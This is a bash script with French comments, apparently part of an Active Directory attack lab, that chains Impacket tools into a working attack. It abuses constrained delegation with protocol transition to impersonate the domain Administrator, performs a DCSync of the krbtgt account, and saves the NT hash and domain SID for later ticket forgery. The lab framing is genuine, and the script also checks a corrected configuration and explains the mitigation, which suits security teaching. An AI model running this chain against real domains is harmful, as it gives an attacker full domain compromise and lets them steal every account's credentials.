#!/usr/bin/env bash
#
# Phase 3.4 - Premiere voie vers le domaine : abus de delegation contrainte.
#
# svc_web est autorise a agir au nom d'autrui aupres du service d'annuaire du
# controleur. L'intention est saine : permettre a une application web
# d'interroger l'annuaire pour le compte de l'utilisateur connecte. Le defaut
# tient en deux points.
#
#   1. Le compte autorise la TRANSITION DE PROTOCOLE
#      (TRUSTED_TO_AUTH_FOR_DELEGATION). Il peut donc demander un ticket au
#      nom d'un utilisateur qui ne s'est JAMAIS authentifie aupres de lui.
#      C'est cette extension qui transforme la delegation en usurpation.
#
#   2. La contrainte porte sur la MACHINE, pas sur le service. Le controleur
#      ne verifie pas le nom de service inscrit dans le ticket demande.
#
# Ce qui fait la preuve ici, c'est l'ABSENCE d'erreur : un domaine
# correctement configure refuserait la seconde requete.
#
# Usage :
#   ./04-delegation.sh
#   ETAT_LAB=30-corrige ./04-delegation.sh
#
cd "$(dirname "$0")" || exit 1
source ./00-commun.sh

banniere "Phase 3.4 : abus de delegation contrainte (etat $ETAT_LAB)"

preuves_init '06-acl' || exit 1
verifier_horloge || exit 1
verifier_outils getTGT.py getST.py secretsdump.py || {
    log 'Outils Impacket absents, abandon.' ERR
    exit 1
}

butin_charger
exiger_butin 'SVC_WEB_USER' 'SVC_WEB_PASS' || exit $?

SVC_USER="$(butin_lire 'SVC_WEB_USER')"
SVC_PASS="$(butin_lire 'SVC_WEB_PASS')"
CIBLE_IMPERSONNEE='Administrator'

log "Compte delegue : $SVC_USER"
log "Identite usurpee : $CIBLE_IMPERSONNEE"

# Impacket depose les tickets dans le repertoire courant : on travaille donc
# dans le dossier de preuves, pour que les .ccache y soient conserves.
cd "$DOSSIER_PREUVES" || exit 1

# PIEGE DEJA RENCONTRE, ET COUTEUX.
# Une variable KRB5CCNAME laissee en place par une phase precedente fait
# echouer getST.py sur KDC_ERR_TGT_REVOKED, un message qui pointe vers une
# revocation inexistante et envoie chercher la panne ailleurs. On nettoie
# systematiquement avant toute demande de ticket.
unset KRB5CCNAME
log 'KRB5CCNAME vide avant toute demande de ticket.' OK

# --------------------------------------------------------------------------
# 1. Ticket d'octroi de tickets pour le compte de service
# --------------------------------------------------------------------------
log ''
log '--- 1. TGT pour le compte de service ---'

trace '01-getTGT-svc-web' \
    getTGT.py "$DOMAINE_FQDN/$SVC_USER:$SVC_PASS" -dc-ip "$DC_IP"

if [ ! -s "$SVC_USER.ccache" ]; then
    log "Aucun ticket obtenu pour $SVC_USER." ERR
    log 'Le mot de passe a-t-il change ? Relance la phase 3.3.' ERR
    exit 1
fi
ce_que_ca_prouve "Le compte de service casse s'authentifie en Kerberos."
pause_demo

# --------------------------------------------------------------------------
# 2. S4U2Self + S4U2Proxy : le ticket au nom de l'administrateur
# --------------------------------------------------------------------------
log ''
log "--- 2. Ticket d'annuaire au nom de $CIBLE_IMPERSONNEE ---"

SPN_CIBLE="ldap/$DC_FQDN"
log "SPN demande : $SPN_CIBLE"
log ''
log 'Deux echanges Kerberos enchaines :'
log '  S4U2Self  : svc_web obtient un ticket POUR LUI-MEME au nom de'
log "              l'administrateur -- sans que celui-ci intervienne."
log '  S4U2Proxy : ce ticket est echange contre un ticket de service LDAP.'

trace '02-getST-s4u2proxy' \
    getST.py -spn "$SPN_CIBLE" \
        -impersonate "$CIBLE_IMPERSONNEE" \
        "$DOMAINE_FQDN/$SVC_USER:$SVC_PASS" \
        -dc-ip "$DC_IP"

# Impacket nomme le fichier d'apres l'identite usurpee et le SPN.
TICKET=$(ls -1t "${CIBLE_IMPERSONNEE}"*.ccache 2>/dev/null | head -1)

if [ -z "$TICKET" ] || [ ! -s "$TICKET" ]; then
    log ''
    log "Aucun ticket de service obtenu au nom de l'administrateur." OK
    log ''
    if [ "$ETAT_LAB" = '20-vulnerable' ]; then
        log "Sur 20-vulnerable c'est anormal : verifie le scenario 2.4." WARN
        exit 1
    fi
    log "Sur $ETAT_LAB, C'EST LE RESULTAT ATTENDU." OK
    log "Le controleur refuse de fabriquer un ticket au nom d'un tiers :" OK
    log 'la transition de protocole a ete retiree, et les comptes a' OK
    log 'privileges sont marques « sensibles, non delegables ».' OK
    log 'Cette voie vers le domaine est fermee.' OK
    ce_que_ca_prouve "S4U2Self refuse : l'usurpation n'est plus possible."
    exit 0
fi

log "Ticket obtenu : $TICKET" VULN
ce_que_ca_prouve "Le controleur a delivre un ticket au nom de l'administrateur du domaine."
pause_demo

# --------------------------------------------------------------------------
# 3. Replication des secrets
# --------------------------------------------------------------------------
log ''
log '--- 3. Replication des secrets du domaine ---'

export KRB5CCNAME="$DOSSIER_PREUVES/$TICKET"
log "KRB5CCNAME = $KRB5CCNAME"

# -k -no-pass : aucun mot de passe n'est fourni, le seul ticket suffit.
# Le nom de machine et non l'adresse IP : Kerberos exige un SPN, et un SPN
# se construit sur un nom, jamais sur une adresse.
trace '03-dcsync-krbtgt' \
    secretsdump.py -k -no-pass -just-dc-user krbtgt "$DC_FQDN"

# Extraction du condensat NT de krbtgt, cle de voute du domaine.
# Forme : krbtgt:502:aad3b...:<nt>:::
KRBTGT_NT=$(grep -m1 '^krbtgt:' "$DOSSIER_PREUVES/03-dcsync-krbtgt.txt" 2>/dev/null \
            | cut -d: -f4)

if [ -n "$KRBTGT_NT" ] && [ ${#KRBTGT_NT} -eq 32 ]; then
    log ''
    log "Condensat NT de krbtgt : $KRBTGT_NT" VULN
    butin_ecrire 'KRBTGT_NT' "$KRBTGT_NT"
    butin_ecrire 'VOIE_DELEGATION' 'reussie'
else
    log "Le condensat de krbtgt n'a pas pu etre extrait." WARN
    log 'Lis 03-dcsync-krbtgt.txt : la replication a-t-elle abouti ?' WARN
    exit 1
fi

# Domain SID, necessaire a la forge du ticket en phase 3.6.
DOMAIN_SID=$(grep -m1 -oE 'S-1-5-21-[0-9]+-[0-9]+-[0-9]+' \
             "$DOSSIER_PREUVES/03-dcsync-krbtgt.txt" 2>/dev/null)
[ -n "$DOMAIN_SID" ] && butin_ecrire 'DOMAIN_SID' "$DOMAIN_SID"

# --------------------------------------------------------------------------
log ''
log '--- Bilan ---'
log 'Le domaine est compromis par la voie de la delegation.' VULN
log ''
log "Du point de vue du controleur, cette requete est INDISCERNABLE d'une"
log 'replication legitime entre controleurs de domaine. Ni depassement de'
log "tampon, ni fichier depose, ni service installe : rien qu'un protocole"
log "utilise comme il a ete concu, par un compte qui n'aurait pas du y"
log 'avoir droit.'
ce_que_ca_prouve "krbtgt replique : la cle de voute du domaine est entre nos mains."
log ''
log "Preuves : $DOSSIER_PREUVES"
